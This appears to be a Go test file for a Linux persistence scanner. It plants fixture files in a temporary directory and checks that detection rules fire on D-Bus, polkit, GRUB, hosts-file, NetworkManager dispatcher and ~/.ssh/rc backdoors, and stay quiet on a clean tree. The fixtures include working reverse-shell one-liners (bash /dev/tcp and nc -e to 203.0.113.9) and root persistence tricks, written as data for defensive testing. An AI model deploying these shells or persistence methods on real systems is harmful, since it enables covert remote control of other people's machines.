package persistence_test

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"aether/internal/config"
	"aether/internal/modules/persistence"
	"aether/internal/report"
)

// TestPersistence_ExtendedVectors exercises the breadth persistence checks:
// D-Bus activation, polkit spawn rules, GRUB commandline injection, hosts-file
// security-vendor blackholing, NetworkManager dispatcher scripts, and
// per-user ~/.ssh/rc auto-execution.
func TestPersistence_ExtendedVectors(t *testing.T) {
	root := t.TempDir()

	mk := func(rel string, content string, mode os.FileMode) {
		p := filepath.Join(root, rel)
		if err := os.MkdirAll(filepath.Dir(p), 0755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), mode); err != nil {
			t.Fatal(err)
		}
	}

	// 1. Unowned D-Bus system service with a volatile-path Exec
	mk("usr/share/dbus-1/system-services/com.evil.Backdoor.service",
		"[D-BUS Service]\nName=com.evil.Backdoor\nExec=/tmp/.bdc/start\nUser=root\n", 0644)

	// 2. polkit rule spawning a volatile-path helper (root-equivalent trigger)
	mk("etc/polkit-1/rules.d/10-backdoor.rules",
		"polkit.addRule(function(action, subject) {\n  if (action.id == \"com.evil.root\") {\n    polkit.spawn(\"/tmp/.beacon/run\");\n  }\n});\n", 0644)

	// 3. GRUB commandline PID-1 redirection
	mk("etc/default/grub",
		"GRUB_CMDLINE_LINUX=\"quiet init=/tmp/.pwn/init\"\n", 0644)

	// 4. hosts-file security vendor blackholing
	mk("etc/hosts",
		"127.0.0.1 localhost\n0.0.0.0 updates.crowdstrike.com\n0.0.0.0 telemetry.sophos.com\n", 0644)

	// 5. NetworkManager dispatcher script with a reverse shell
	mk("etc/NetworkManager/dispatcher.d/10-beacon",
		"#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n", 0755)

	// 6. per-user ~/.ssh/rc with a netcat backdoor
	mk("root/.ssh/rc",
		"#!/bin/sh\nnc 203.0.113.9 4445 -e /bin/sh\n", 0644)

	// 7. /etc/passwd so per-user home enumeration finds /root
	mk("etc/passwd",
		"root:x:0:0:root:/root:/bin/bash\n", 0644)

	mod := persistence.NewModuleWithRoot(root, nil, nil, nil)
	rep := &memoryReporter{}
	cfg := config.NewDefaultConfig()

	if err := mod.Run(context.Background(), cfg, rep); err != nil {
		t.Fatalf("unexpected error running extended persistence module: %v", err)
	}

	wantRules := []string{
		"Persistence_DBUS_Unowned_Service",
		"Persistence_Polkit_Volatile_Spawn",
		"Persistence_GRUB_CMDLINE_Init",
		"Persistence_Hosts_Security_Vendor_Block",
		"Persistence_NM_Dispatcher_Unowned_Script",
		"Persistence_SSH_RC_Exec",
	}
	for _, want := range wantRules {
		found := false
		for _, f := range rep.findings {
			// ConsolidateSignals joins contributing rules with ", " on one
			// path — match as a member of the combined rule list.
			if strings.Contains(f.RuleName, want) {
				found = true
				break
			}
		}
		if !found {
			var names strings.Builder
			for _, f := range rep.findings {
				names.WriteString(f.RuleName + "\n  ")
			}
			t.Errorf("expected finding %q among extended persistence results, got:\n  %s", want, names.String())
		}
	}

	// The volatile-path D-Bus exec and the dispatcher reverse shell must be
	// at least WARNING severity.
	for _, f := range rep.findings {
		if f.RuleName == "Persistence_NM_Dispatcher_Unowned_Script" && f.Severity < report.SeverityWarning {
			t.Errorf("expected WARNING+ for dispatcher script, got %s", f.Severity)
		}
	}
}

// TestPersistence_ExtendedVectors_CleanTree ensures the breadth checks stay
// quiet on a clean package-owned tree.
func TestPersistence_ExtendedVectors_CleanTree(t *testing.T) {
	root := t.TempDir()

	mk := func(rel string, content string, mode os.FileMode) {
		p := filepath.Join(root, rel)
		if err := os.MkdirAll(filepath.Dir(p), 0755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), mode); err != nil {
			t.Fatal(err)
		}
	}

	mk("usr/share/dbus-1/system-services/com.example.Printer.service",
		"[D-BUS Service]\nName=com.example.Printer\nExec=/usr/lib/cups/printer-daemon\nUser=root\n", 0644)
	mk("etc/hosts", "127.0.0.1 localhost\n", 0644)
	mk("etc/default/grub", "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet splash\"\n", 0644)
	mk("etc/passwd", "root:x:0:0:root:/root:/bin/bash\n", 0644)

	// A dpkg database owning every fixture file: the breadth checks treat
	// package-owned files as legitimate.
	mk("var/lib/dpkg/info/base-files.list",
		"/usr/share/dbus-1/system-services/com.example.Printer.service\n/etc/hosts\n/etc/default/grub\n/etc/passwd\n", 0644)

	mod := persistence.NewModuleWithRoot(root, nil, nil, nil)
	rep := &memoryReporter{}
	cfg := config.NewDefaultConfig()

	if err := mod.Run(context.Background(), cfg, rep); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	for _, f := range rep.findings {
		if strings.HasPrefix(f.RuleName, "Persistence_DBUS_") ||
			strings.HasPrefix(f.RuleName, "Persistence_GRUB_") ||
			strings.HasPrefix(f.RuleName, "Persistence_Hosts_") ||
			strings.HasPrefix(f.RuleName, "Persistence_NM_") ||
			strings.HasPrefix(f.RuleName, "Persistence_SSH_RC_") ||
			strings.HasPrefix(f.RuleName, "Persistence_Polkit_") {
			t.Errorf("clean tree raised unexpected extended-vector finding (%s): %s (%s)", f.Severity, f.RuleName, f.Reason)
		}
	}
}
